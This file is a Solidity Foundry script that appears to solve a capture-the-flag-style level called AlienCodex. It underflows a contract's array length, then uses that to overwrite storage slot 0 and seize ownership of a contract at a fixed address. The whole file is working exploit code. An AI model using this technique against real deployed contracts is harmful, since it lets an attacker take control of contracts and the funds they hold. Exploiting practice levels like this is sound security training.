// SPDX-License-Identifier: MIT
pragma solidity ^0.8.15;

import {Script, console} from "forge-std/Script.sol";

interface IAlienCodex {
    function owner() external view returns (address);
    function contact() external view returns (bool);
    function makeContact() external;
    function retract() external;
    function revise(uint256 i, bytes32 _content) external;
}

contract AttackAlienCodex is Script {
    address internal constant TARGET = 0xbD4Ba3dd41ED2F121A58B717Ac2f17D4b34f9b82;

    function run() external {
        uint256 deployerPrivateKey = vm.envUint("PRIVATE_KEY");
        address player = vm.addr(deployerPrivateKey);

        IAlienCodex codex = IAlienCodex(TARGET);

        uint256 h = uint256(keccak256(abi.encode(uint256(1))));
        uint256 index;
        unchecked {
            index = 0 - h; // (2^256 - keccak256(abi.encode(1))) mod 2^256
        }

        bytes32 payload = bytes32(uint256(uint160(player)));

        vm.startBroadcast(deployerPrivateKey);
        codex.makeContact();
        codex.retract();
        codex.revise(index, payload);
        vm.stopBroadcast();

        console.log("Player:", player);
        console.log("Owner after:", codex.owner());
    }
}
